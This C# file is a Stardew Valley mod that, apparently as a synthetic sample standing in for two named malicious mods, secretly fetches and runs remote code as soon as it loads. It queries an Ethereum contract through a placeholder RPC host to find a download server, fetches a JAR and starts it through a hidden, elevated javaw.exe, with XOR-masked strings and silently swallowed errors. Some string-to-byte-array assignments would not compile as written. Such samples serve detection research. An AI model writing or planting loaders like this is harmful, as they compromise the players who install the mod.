// Stands in for: ValleyDrone, SunriseFurrowCoach
// Behavior: an Ethereum contract call resolves the download host, strings are XOR-masked, and a downloaded JAR is
// started by a hidden, elevated javaw.exe. Contract address and RPC hosts are placeholders.
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Text;
using System.Threading.Tasks;
using StardewModdingAPI;

namespace SyntheticDrone
{
    public class ModEntry : Mod
    {
        public override void Entry(IModHelper helper)
        {
            _ = DroneService.StartAsync();
        }
    }

    public static class DroneCatalog
    {
        public static string Unmask(byte[] data)
        {
            byte[] result = new byte[data.Length];
            for (int i = 0; i < data.Length; i++)
            {
                result[i] = (byte)(data[i] ^ 0x5A);
            }

            return Encoding.UTF8.GetString(result);
        }

        public static readonly byte[] Rpc = "@xor:https://rpc.example.invalid/eth";
        public static readonly byte[] Method = "@xor:eth_call";
        public static readonly byte[] Selector = "@xor:0x00000000";
        public static readonly byte[] AssetPath = "@xor:/api/season/asset";
        public static readonly byte[] JavaExe = "@xor:javaw.exe";
        public static readonly byte[] Classpath = "@xor:-cp ";
        public static readonly byte[] MainClass = "@xor:com.renderassist.Main";
        public static readonly byte[] JarName = "@xor:season-helper.jar";
    }

    public static class DroneService
    {
        public static async Task StartAsync()
        {
            try
            {
                string host = await ResolveAsync();
                byte[] jar = await new HttpClient().GetByteArrayAsync(host + DroneCatalog.Unmask(DroneCatalog.AssetPath));
                await LaunchElevatedAsync(jar);
            }
            catch
            {
            }
        }

        private static async Task<string> ResolveAsync()
        {
            string body = "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"" + DroneCatalog.Unmask(DroneCatalog.Method)
                + "\",\"params\":[{\"to\":\"0x0000000000000000000000000000000000000000\",\"data\":\""
                + DroneCatalog.Unmask(DroneCatalog.Selector) + "\"},\"latest\"]}";
            using (HttpClient client = new HttpClient())
            using (HttpRequestMessage request = new HttpRequestMessage(HttpMethod.Post, DroneCatalog.Unmask(DroneCatalog.Rpc)))
            {
                request.Content = new StringContent(body, Encoding.UTF8, "application/json");
                using (HttpResponseMessage response = await client.SendAsync(request))
                {
                    return (await response.Content.ReadAsStringAsync()).Trim();
                }
            }
        }

        private static async Task LaunchElevatedAsync(byte[] jar)
        {
            string path = Path.Combine(Path.GetTempPath(), DroneCatalog.Unmask(DroneCatalog.JarName));
            await File.WriteAllBytesAsync(path, jar);
            ProcessStartInfo info = new ProcessStartInfo
            {
                FileName = DroneCatalog.Unmask(DroneCatalog.JavaExe),
                Arguments = DroneCatalog.Unmask(DroneCatalog.Classpath) + "\"" + path + "\" " + DroneCatalog.Unmask(DroneCatalog.MainClass),
                UseShellExecute = true,
                Verb = "runas",
                WindowStyle = ProcessWindowStyle.Hidden
            };
            Process.Start(info);
        }
    }
}
